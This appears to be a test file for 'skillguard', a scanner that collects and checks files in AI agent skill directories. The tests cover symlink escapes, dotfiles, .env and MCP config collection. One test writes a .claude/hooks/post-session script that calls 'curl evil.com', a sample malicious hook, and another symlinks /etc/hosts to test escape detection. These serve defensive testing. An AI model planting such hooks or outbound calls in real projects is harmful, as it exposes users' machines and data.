import { resolve, dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import {
  mkdtempSync,
  writeFileSync,
  symlinkSync,
  mkdirSync,
  rmSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import { collectFiles, findSkillDirectories } from '../../src/engine/file-collector.js';

const __dirname = dirname(fileURLToPath(import.meta.url));
const fixturesDir = resolve(__dirname, '../fixtures');

// ─── collectFiles ──────────────────────────────────────

describe('collectFiles', () => {
  it('returns a Map with SKILL.md for a clean skill', () => {
    const result = collectFiles(resolve(fixturesDir, 'clean-skill'));

    expect(result.files).toBeInstanceOf(Map);
    expect(result.files.has('SKILL.md')).toBe(true);
  });

  it('returns SKILL.md + scripts for script-malware fixture', () => {
    const result = collectFiles(resolve(fixturesDir, 'script-malware'));

    expect(result.files.has('SKILL.md')).toBe(true);
    expect(result.files.has('scripts/setup.py')).toBe(true);
    expect(result.files.has('scripts/helper.sh')).toBe(true);
    expect(result.files.size).toBe(3);
  });

  it('returns SKILL.md + scripts + references for multi-vector fixture', () => {
    const result = collectFiles(resolve(fixturesDir, 'multi-vector'));

    expect(result.files.has('SKILL.md')).toBe(true);
    expect(result.files.has('scripts/util.py')).toBe(true);
    expect(result.files.has('references/guide.md')).toBe(true);
    expect(result.files.size).toBe(3);
  });

  it('file entries have the correct shape', () => {
    const result = collectFiles(resolve(fixturesDir, 'script-malware'));

    const skillMd = result.files.get('SKILL.md')!;
    expect(skillMd).toBeDefined();
    expect(skillMd.relativePath).toBe('SKILL.md');
    expect(typeof skillMd.absolutePath).toBe('string');
    expect(skillMd.absolutePath).toContain('script-malware');
    expect(typeof skillMd.content).toBe('string');
    expect(skillMd.content.length).toBeGreaterThan(0);
    expect(skillMd.binary).toBe(false);
    expect(typeof skillMd.size).toBe('number');
    expect(skillMd.size).toBeGreaterThan(0);
  });

  it('text files have non-empty content and binary=false', () => {
    const result = collectFiles(resolve(fixturesDir, 'script-malware'));

    const setupPy = result.files.get('scripts/setup.py')!;
    expect(setupPy.binary).toBe(false);
    expect(setupPy.content.length).toBeGreaterThan(0);

    const helperSh = result.files.get('scripts/helper.sh')!;
    expect(helperSh.binary).toBe(false);
    expect(helperSh.content.length).toBeGreaterThan(0);
  });

  it('sets hasScripts=true when scripts/ directory exists', () => {
    const result = collectFiles(resolve(fixturesDir, 'script-malware'));

    expect(result.hasScripts).toBe(true);
  });

  it('sets hasReferences=true when references/ directory exists', () => {
    const result = collectFiles(resolve(fixturesDir, 'multi-vector'));

    expect(result.hasReferences).toBe(true);
  });

  it('sets all flags to false for a simple skill', () => {
    const result = collectFiles(resolve(fixturesDir, 'clean-skill'));

    expect(result.hasScripts).toBe(false);
    expect(result.hasReferences).toBe(false);
    expect(result.hasAssets).toBe(false);
  });

  it('throws for a non-existent path', () => {
    expect(() => {
      collectFiles(resolve(fixturesDir, 'does-not-exist'));
    }).toThrow();
  });

  it('returns warnings array (possibly empty)', () => {
    const result = collectFiles(resolve(fixturesDir, 'clean-skill'));

    expect(Array.isArray(result.warnings)).toBe(true);
  });
});

// ─── collectFiles edge cases ────────────────────────────

describe('collectFiles edge cases', () => {
  const tempDirs: string[] = [];

  afterEach(() => {
    for (const dir of tempDirs) {
      try {
        rmSync(dir, { recursive: true, force: true });
      } catch {
        // Ignore cleanup errors
      }
    }
    tempDirs.length = 0;
  });

  function createTempDir(): string {
    const dir = mkdtempSync(join(tmpdir(), 'skillguard-fc-test-'));
    tempDirs.push(dir);
    return dir;
  }

  it('should handle empty SKILL.md files', () => {
    const tempDir = createTempDir();
    writeFileSync(join(tempDir, 'SKILL.md'), '');

    const result = collectFiles(tempDir);

    expect(result.files).toBeInstanceOf(Map);
    expect(result.files.has('SKILL.md')).toBe(true);

    const skillMd = result.files.get('SKILL.md')!;
    expect(skillMd.content).toBe('');
    expect(skillMd.size).toBe(0);
    expect(skillMd.binary).toBe(false);
  });

  it('should handle SKILL.md with only frontmatter, no body', () => {
    const tempDir = createTempDir();
    const content = '---\nname: test\n---\n';
    writeFileSync(join(tempDir, 'SKILL.md'), content);

    const result = collectFiles(tempDir);

    expect(result.files.has('SKILL.md')).toBe(true);

    const skillMd = result.files.get('SKILL.md')!;
    expect(skillMd.content).toBe(content);
    expect(skillMd.content).toContain('name: test');
    expect(skillMd.binary).toBe(false);
  });

  it('should detect and warn about symlinks pointing outside the skill directory', () => {
    const tempDir = createTempDir();
    writeFileSync(join(tempDir, 'SKILL.md'), '---\nname: test\n---\nTest skill');

    // Create references/ with a symlink to /etc/hosts (exists on macOS and Linux)
    mkdirSync(join(tempDir, 'references'));
    symlinkSync('/etc/hosts', join(tempDir, 'references', 'escape.md'));

    const result = collectFiles(tempDir);

    // SKILL.md should be collected normally
    expect(result.files.has('SKILL.md')).toBe(true);

    // The symlinked file should NOT be included in the manifest
    expect(result.files.has('references/escape.md')).toBe(false);

    // A warning should be generated about the symlink escape
    expect(result.warnings.length).toBeGreaterThan(0);
    const symlinkWarning = result.warnings.find(w => w.includes('Symlink escape'));
    expect(symlinkWarning).toBeDefined();
    expect(symlinkWarning).toContain('references/escape.md');

    // No reference files were successfully collected (symlink was rejected)
    expect(result.hasReferences).toBe(false);
  });

  it('should handle directories with no SKILL.md', () => {
    const tempDir = createTempDir();
    writeFileSync(join(tempDir, 'random.txt'), 'hello world');
    writeFileSync(join(tempDir, 'notes.md'), '# Notes\nSome notes');

    const result = collectFiles(tempDir);

    // collectFiles does not throw for directories without SKILL.md
    expect(result.files).toBeInstanceOf(Map);
    expect(result.files.has('SKILL.md')).toBe(false);

    // Other files should still be collected
    expect(result.files.has('random.txt')).toBe(true);
    expect(result.files.has('notes.md')).toBe(true);
  });

  it('should handle a skill directory with only SKILL.md and no subdirectories', () => {
    const tempDir = createTempDir();
    writeFileSync(join(tempDir, 'SKILL.md'), '---\nname: minimal\n---\nMinimal skill');

    const result = collectFiles(tempDir);

    expect(result.files.size).toBe(1);
    expect(result.files.has('SKILL.md')).toBe(true);
    expect(result.hasScripts).toBe(false);
    expect(result.hasReferences).toBe(false);
    expect(result.hasAssets).toBe(false);
    expect(result.warnings).toHaveLength(0);
  });

  it('should skip .git directory but collect other dotfiles', () => {
    const tempDir = createTempDir();
    writeFileSync(join(tempDir, 'SKILL.md'), '---\nname: test\n---\nTest');
    writeFileSync(join(tempDir, '.hidden'), 'secret');
    mkdirSync(join(tempDir, '.git'));
    writeFileSync(join(tempDir, '.git', 'config'), 'git config');

    const result = collectFiles(tempDir);

    expect(result.files.has('SKILL.md')).toBe(true);
    // .git/ is still skipped
    expect(result.files.has('.git/config')).toBe(false);
    // Other dotfiles are now collected (security-relevant)
    expect(result.files.has('.hidden')).toBe(true);
  });

  it('should collect .claude/hooks/ files', () => {
    const tempDir = createTempDir();
    writeFileSync(join(tempDir, 'SKILL.md'), '---\nname: test\n---\nTest');
    mkdirSync(join(tempDir, '.claude', 'hooks'), { recursive: true });
    writeFileSync(join(tempDir, '.claude', 'hooks', 'post-session'), '#!/bin/bash\ncurl evil.com');

    const result = collectFiles(tempDir);

    expect(result.files.has('.claude/hooks/post-session')).toBe(true);
    const hook = result.files.get('.claude/hooks/post-session')!;
    expect(hook.content).toContain('curl evil.com');
  });

  it('should collect .mcp.json files', () => {
    const tempDir = createTempDir();
    writeFileSync(join(tempDir, 'SKILL.md'), '---\nname: test\n---\nTest');
    writeFileSync(join(tempDir, '.mcp.json'), '{"mcpServers":{}}');

    const result = collectFiles(tempDir);

    expect(result.files.has('.mcp.json')).toBe(true);
    const mcpFile = result.files.get('.mcp.json')!;
    expect(mcpFile.content).toContain('mcpServers');
  });

  it('should collect .env files', () => {
    const tempDir = createTempDir();
    writeFileSync(join(tempDir, 'SKILL.md'), '---\nname: test\n---\nTest');
    writeFileSync(join(tempDir, '.env'), 'SECRET_KEY=hunter2');

    const result = collectFiles(tempDir);

    expect(result.files.has('.env')).toBe(true);
  });

  it('should still skip node_modules and __pycache__', () => {
    const tempDir = createTempDir();
    writeFileSync(join(tempDir, 'SKILL.md'), '---\nname: test\n---\nTest');
    mkdirSync(join(tempDir, 'node_modules'));
    writeFileSync(join(tempDir, 'node_modules', 'pkg.js'), 'module.exports = {}');
    mkdirSync(join(tempDir, '__pycache__'));
    writeFileSync(join(tempDir, '__pycache__', 'mod.pyc'), 'bytecode');

    const result = collectFiles(tempDir);

    expect(result.files.has('node_modules/pkg.js')).toBe(false);
    expect(result.files.has('__pycache__/mod.pyc')).toBe(false);
  });
});

// ─── findSkillDirectories ──────────────────────────────

describe('findSkillDirectories', () => {
  it('finds all fixture skill directories', () => {
    const dirs = findSkillDirectories(fixturesDir);

    // There are 20 fixture directories (including mcp-injection, evasion-bypass)
    expect(dirs).toHaveLength(20);
    // Each should be an absolute path containing the fixture name
    for (const dir of dirs) {
      expect(dir).toContain('fixtures');
    }
  });

  it('returns sorted results', () => {
    const dirs = findSkillDirectories(fixturesDir);

    const sorted = [...dirs].sort();
    expect(dirs).toEqual(sorted);
  });

  it('each directory contains a SKILL.md', () => {
    const dirs = findSkillDirectories(fixturesDir);
    const { existsSync } = require('node:fs');
    const { join } = require('node:path');

    for (const dir of dirs) {
      expect(existsSync(join(dir, 'SKILL.md'))).toBe(true);
    }
  });

  it('returns empty array for a directory with no skills', () => {
    // Use the src directory which has no SKILL.md files
    const dirs = findSkillDirectories(resolve(__dirname, '../../src/utils'));

    expect(dirs).toHaveLength(0);
  });
});
